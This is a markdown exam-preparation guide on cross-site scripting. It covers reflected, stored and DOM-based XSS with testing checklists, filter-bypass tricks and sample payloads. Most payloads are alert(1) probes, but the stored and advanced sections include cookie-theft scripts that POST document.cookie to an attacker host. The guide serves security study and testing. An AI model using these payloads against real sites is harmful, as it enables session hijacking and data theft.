
# 🛡️ Cross-Site Scripting (XSS) Exam Preparation

## 🗂️ Checklist for XSS Testing

### 1️⃣ Reflected XSS
#### 🛠️ Steps
1. **Test Reflection Points**:
   - Inject `<script>alert(1)</script>` into input fields and observe the response.
2. **Experiment with Encoded Payloads**:
   - `%3Cscript%3Ealert(1)%3C%2Fscript%3E` (URL encoding).
3. **Bypass Filters**:
   - Test with alternate tags: `<img src=x onerror=alert(1)>`.
   - Use event handlers: `<body onresize=alert(1)>`.

---

### 2️⃣ Stored XSS
#### 🛠️ Steps
1. **Identify Persistent Inputs**:
   - Test fields like comments, messages, or profiles.
2. **Inject Persistent Payloads**:
   - `<script>fetch('https://attacker.com', { method: 'POST', body: document.cookie })</script>`.
3. **Verify Execution**:
   - Ensure the payload triggers when the target views the page.

---

### 3️⃣ DOM-Based XSS
#### 🛠️ Steps
1. **Locate Vulnerable Sinks**:
   - Use tools like DOM Invader to identify `document.write`, `eval`, etc.
2. **Inject URL Payloads**:
   - `?q="><script>alert(1)</script>` or `?storeId="><img src=1 onerror=alert(1)>`.
3. **Inspect Reflection**:
   - Confirm payload execution by interacting with the modified DOM.

---

### 4️⃣ Advanced XSS Exploits
#### 🛠️ Techniques
1. **Cookie Theft**:
   - `<script>fetch('https://BURP-COLLABORATOR', { method: 'POST', body: document.cookie })</script>`.
2. **Event-Based Exploits**:
   - Use attributes like `onmouseover`, `onfocus` to trigger JavaScript.
3. **Bypass HTML Encoding**:
   - Test payloads inside attributes, such as `javascript:alert(1)` in `href`.

---

## 🌐 Mind Map for XSS Vulnerabilities

### Central Node: Cross-Site Scripting (XSS)
- **Types of XSS**:
  - Reflected: Input reflected directly in the response.
  - Stored: Payload stored in the server and executed for other users.
  - DOM-Based: Payload executed via client-side JavaScript manipulation.
- **Injection Points**:
  - HTML context: Break out of tags (e.g., `<script>`).
  - Attribute context: Inject into attributes like `src` or `href`.
  - JavaScript context: Break out of strings (e.g., `';alert(1)//`).
- **Payloads**:
  - `<img src=x onerror=alert(1)>`.
  - `<svg onload=alert(1)>`.
  - `<a href=javascript:alert(1)>Click me</a>`.
- **Exfiltration Techniques**:
  - Stealing cookies.
  - Sending sensitive data to attacker-controlled servers.

---

## 📌 Key Highlights and Techniques
- **Payload Examples**:
  - `<script>alert(1)</script>`: Simple script execution.
  - `<img src=x onerror=alert(1)>`: Event handler-based execution.
  - `"><svg onload=alert(1)>`: Breaking out of attributes.
- **Bypass Techniques**:
  - Use alternate encoding (e.g., URL encoding).
  - Test for non-standard tags and events (e.g., `<body onresize>`).
- **Tools for Testing**:
  - **Burp Suite**: Repeater, Intruder, DOM Invader.
  - **Browser Developer Tools**: Inspect reflection and execution points.

---

## ✅ Best Practices for Exam Success
1. **Understand Contexts**:
   - Identify if payload lands in HTML, attribute, or JavaScript context.
2. **Craft Targeted Payloads**:
   - Tailor payloads to bypass specific filters.
3. **Use Tools Effectively**:
   - Leverage Burp Suite and cheat sheets for efficient testing.
4. **Document Findings**:
   - Record successful payloads and test cases for reporting.

---
